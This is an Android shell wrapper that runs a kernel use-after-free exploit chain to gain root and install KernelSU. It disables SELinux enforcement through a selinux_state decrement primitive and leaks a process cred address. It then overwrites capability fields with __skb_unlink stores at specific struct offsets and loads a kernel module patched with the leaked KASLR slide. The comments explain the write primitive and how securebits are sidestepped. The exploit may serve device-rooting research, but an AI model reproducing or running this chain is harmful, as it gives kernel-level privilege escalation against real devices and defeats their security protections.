#!/system/bin/sh
# Full 56661 -> KernelSU chain for the branch test.
# Prerequisites staged in /data/local/tmp:
#   ek56661 engine, ksud-cleanroom, hb-manager.ko (source), ko_patch,
#   syms_kernel.txt, ek56661-post.sh.
# The post child prints the KSU outcome; this wrapper waits for its done
# file before printing HB_CHAIN_DONE, so the app's task status cannot update
# before the real chain has finished.
BIN=${EK56661_ENGINE:-/data/local/tmp/ek56661}
PROFILE=${EK56661_PROFILE:-/data/local/tmp/ek56661.profile}
if [ -f "$PROFILE" ]; then
  run_engine() { "$BIN" --profile "$PROFILE" "$@"; }
else
  run_engine() { "$BIN" "$@"; }
fi
# One UAF hit carries both cap_permitted and cap_bset: cred_caps_off (0x44)
# + cred_fsuid_off (0x34) are passed as a pair, and __skb_unlink's reciprocal
# store sets cap_permitted.  The old 0x28 securebits field is gone: the shell
# securebits are 0x2f and locked, so the cred child makes its mount
# namespace private, remounts /data without MS_NOSUID (in that namespace
# only), and tags the engine and a /system/bin/sh copy with
# security.capability.  File caps survive exec regardless of securebits;
# the F write is gone entirely.
CRED_PERM_OFF=$(sed -n 's/^cred_fsuid_off=//p' "$PROFILE" 2>/dev/null)
CRED_BSET_OFF=$(sed -n 's/^cred_caps_off=//p' "$PROFILE" 2>/dev/null)
[ -n "$CRED_PERM_OFF" ] || CRED_PERM_OFF=0x34
[ -n "$CRED_BSET_OFF" ] || CRED_BSET_OFF=0x44
SH_CAP=/data/local/tmp/hb-sh-cap
finish() {
  rm -f "$SH_CAP"
  RC=${1:-1}
  if [ "${EK56661_SUPPRESS_DONE:-0}" = "1" ]; then
    echo "EK56661_CHAIN_RC=$RC"
  else
    echo "HB_CHAIN_DONE=1 HB_RC=$RC"
  fi
  exit "$RC"
}
PROG=/data/local/tmp/uaf_progress
DONE=/data/local/tmp/ek56661.done
rm -f "$DONE" /data/local/tmp/credinfo /data/local/tmp/credchild_* \
      /data/local/tmp/execprobe_* /data/local/tmp/ek56661mod.ko
: > "$PROG"
echo "$BIN" > /data/local/tmp/ek56661_engine
{
  echo "SELINUX_HIDE=${EK56661_SELINUX_HIDE:-0}"
  echo "ALLOW_SHELL=${EK56661_ALLOW_SHELL:-1}"
  # Same feature switches MagicRoot exposes; the post applies them through
  # `ksud feature set` while the permissive window is still open.
  echo "SU_COMPAT=${EK56661_SU_COMPAT:-1}"
  echo "KERNEL_UMOUNT=${EK56661_KERNEL_UMOUNT:-1}"
  echo "ADB_ROOT=${EK56661_ADB_ROOT:-0}"
  echo "MANAGER_PKG=${EK56661_MANAGER_PKG:-}"
} > /data/local/tmp/ek56661_options

echo "enforce_before=$(cat /sys/fs/selinux/enforce 2>/dev/null)"
export EK56661_POST=/data/local/tmp/ek56661-post.sh

# 0) Open the permissive window with the 56661 engine's own selinux target.
#    This is the same CVE's dataref-decrement primitive (no other chain).
#    If the caller is already permissive (e.g. retrying after a failed post),
#    do not decrement selinux_state again.
ENF_PRE=$(cat /sys/fs/selinux/enforce 2>/dev/null)
if [ "$ENF_PRE" = "0" ]; then
  echo "EK56661_ENFORCE_PRE=0 already_permissive"
else
  i=0
  while [ "$i" -lt 3 ]; do
    i=$((i+1))
    echo "=== SELINUX RUN $i ==="
    run_engine chain2 --attempts 300 --gate 0 --safegate 1 --target selinux
    [ "$(cat /sys/fs/selinux/enforce 2>/dev/null)" = "0" ] && break
  done
  ENF_PRE=$(cat /sys/fs/selinux/enforce 2>/dev/null)
  echo "EK56661_ENFORCE_PRE=$ENF_PRE"
fi
if [ "$ENF_PRE" != "0" ]; then
  echo "EK56661_SELINUX=not_permissive"
  finish 1
fi

run_engine chain2 --attempts 1 --gate 0 --wtarg credleak
TOKEN=$(cut -d' ' -f1 /data/local/tmp/credinfo 2>/dev/null)
CPID=$(cut -d' ' -f2 /data/local/tmp/credinfo 2>/dev/null)
echo "token=$TOKEN cpid=$CPID"
if [ -z "$TOKEN" ] || [ -z "$CPID" ]; then
  echo "EK56661_CRED=missing"
  finish 1
fi

fired() { grep -c "safe_fired" "$PROG" 2>/dev/null; }
ALL_OK=1
# One hit instead of two.  __skb_unlink writes both *(T)=F and *(F)=T-8;
# T=cred+cred_caps_off and F=cred+cred_fsuid_off make the second store land
# its high 32 bits (the cred address's 0xffffffXX prefix, which carries
# SETUID/SYS_MODULE/SYS_ADMIN) on cap_permitted.cap[0] (cred+0x38), while the
# first store lands the same prefix on cap_bset.cap[0] (cred+0x48).  The low
# halves land in the unused cap[1] words.  The engine derives F from the
# leaked cred address, so this run needs no --faddr and never touches a
# 4G-aligned scratch page.  A miss aborts instead of loading a module
# without the capability.
for spec in "$CRED_BSET_OFF,$CRED_PERM_OFF"; do
  BEFORE=$(fired)
  hit=0
  n=0
  while [ "$n" -lt 8 ]; do
    n=$((n+1))
    run_engine chain2 --attempts 200 --gate 0 --safegate 1 --skbhost 1 \
      --wtarg "credinfo:$spec" --target coremode
    AFTER=$(fired)
    if [ "$AFTER" -gt "$BEFORE" ]; then
      echo "=== FIELD $spec HIT run=$n (fired $BEFORE -> $AFTER) ==="
      hit=1
      break
    fi
    echo "=== FIELD $spec miss run=$n ==="
  done
  if [ "$hit" -ne 1 ]; then
    echo "=== FIELD $spec FAILED after $n runs ==="
    ALL_OK=0
    break
  fi
done
if [ "$ALL_OK" -ne 1 ]; then
  echo "EK56661_FIELDS=fail"
  finish 1
fi

SLIDE=$(cat /data/local/tmp/ek56661_slide 2>/dev/null)
echo "slide=${SLIDE:-missing}"
if [ -z "$SLIDE" ] || [ ! -x /data/local/tmp/ko_patch ] || [ ! -f /data/local/tmp/hb-manager.ko ]; then
  echo "EK56661_KO_PATCH=missing_inputs slide=${SLIDE:-none}"
  finish 1
fi
KO_OUT=$(/data/local/tmp/ko_patch /data/local/tmp/hb-manager.ko \
  /data/local/tmp/hb-manager-patched.ko /data/local/tmp/syms_kernel.txt \
  "$SLIDE" "$(uname -r)" 2>&1)
KO_RC=$?
echo "$KO_OUT" | tail -6
echo "EK56661_KO_PATCH_RC=$KO_RC"
if [ "$KO_RC" != "0" ]; then
  finish 1
fi

echo 1 > "/data/local/tmp/credchild_go_$TOKEN"
echo "=== GO WRITTEN for $TOKEN ==="
i=0
while [ "$i" -lt 3000 ]; do
  [ -f "$DONE" ] && break
  sleep 0.1 2>/dev/null || sleep 1
  i=$((i+1))
done
if [ -f "$DONE" ]; then
  cat "$DONE"
  RC=$(sed -n 's/.*EK56661_DONE=\([01]\).*/\1/p' "$DONE" | tail -1)
  [ "$RC" = 1 ] && HB_RC=0 || HB_RC=1
else
  echo "EK56661_DONE=0 reason=timeout"
  HB_RC=1
fi
finish "$HB_RC"
